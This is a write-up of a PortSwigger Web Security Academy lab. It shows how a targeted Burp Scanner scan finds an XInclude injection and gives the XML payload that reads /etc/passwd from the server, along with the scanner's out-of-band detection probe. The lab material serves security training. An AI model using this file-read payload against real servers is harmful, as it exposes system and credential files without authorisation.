---
title: "Fast Detection with Targeted Scanning | PortSwigger"
description: >-
  Fast Detection with Targeted Scanning notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: suitcase
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Fast Detection with Targeted Scanning

### Discovering Vulnerabilities Quickly with Targeted Scanning

{% embed URL="https://portswigger.net/web-security/essential-skills/using-burp-scanner-during-manual-testing/lab-discovering-vulnerabilities-quickly-with-targeted-scanning" %}

#### Lab Context

This lab contains a vulnerability to **read arbitrary files on the server**. /
The goal is to **recover the contents of the `/etc/passwd` file in less than 10 minutes**.

Due to this time constraint, it is recommended to use **Burp Scanner** rather than a full application audit.

#### Contrainte Temporelle

* A ** 10-minute meter** is active from the start of the lab.
* An overall site scan may be too slow.
* It is therefore preferable to **smartly target potentially vulnerable entry points**.

<figure><img src="../../.gitbook/assets/image (3106).png" alt=""><figcaption></figcaption></figure>

#### Methodology

1. **Intercept a relevant HTTP request** with Burp Proxy.

<figure><img src="../../.gitbook/assets/image (3107).png" alt=""><figcaption></figcaption></figure>

Quickly analyze the logic of the query to identify an interesting endpoint.

Run a targeted scan via **Burp Scanner** on this specific query.

<figure><img src="../../.gitbook/assets/image (3108).png" alt=""><figcaption></figcaption></figure>

#### Burp Scan Configuration

* Type of scan selected: **Crawl and Audit**

<figure><img src="../../.gitbook/assets/image (3111).png" alt=""><figcaption></figcaption></figure>

* Mode : **Scan rapide**

Objective: quickly identify a exploitable attack vector

<figure><img src="../../.gitbook/assets/image (3110).png" alt=""><figcaption></figcaption></figure>

#### Vulnerability Identified

The scan reveals a vulnerability of type **XML Injection (XInclude)**.

<figure><img src="../../.gitbook/assets/image (3113).png" alt=""><figcaption></figcaption></figure>

Initial Payload detected by Burp Scanner:

{% code overflow="wrap" %}
```xml
<oid xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include href="http://mrh1ja6l5f029m1pdnomovjvomufik6ludh35s.oastify.com/foo"/></oid>
```
{% endcode %}

This confirms that the server processes **XInclude** entities without restriction.

#### Exploitation: Reading `/etc/passwd`

The payload is modified to include a local system file:

{% code overflow="wrap" %}
```http
productId=<foo xmlns:xi="http://www.w3.org/2001/XInclude">
<xi:include parse="text" href="file:///etc/passwd"/></foo>
id>&storeId=1
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3115).png" alt=""><figcaption></figcaption></figure>
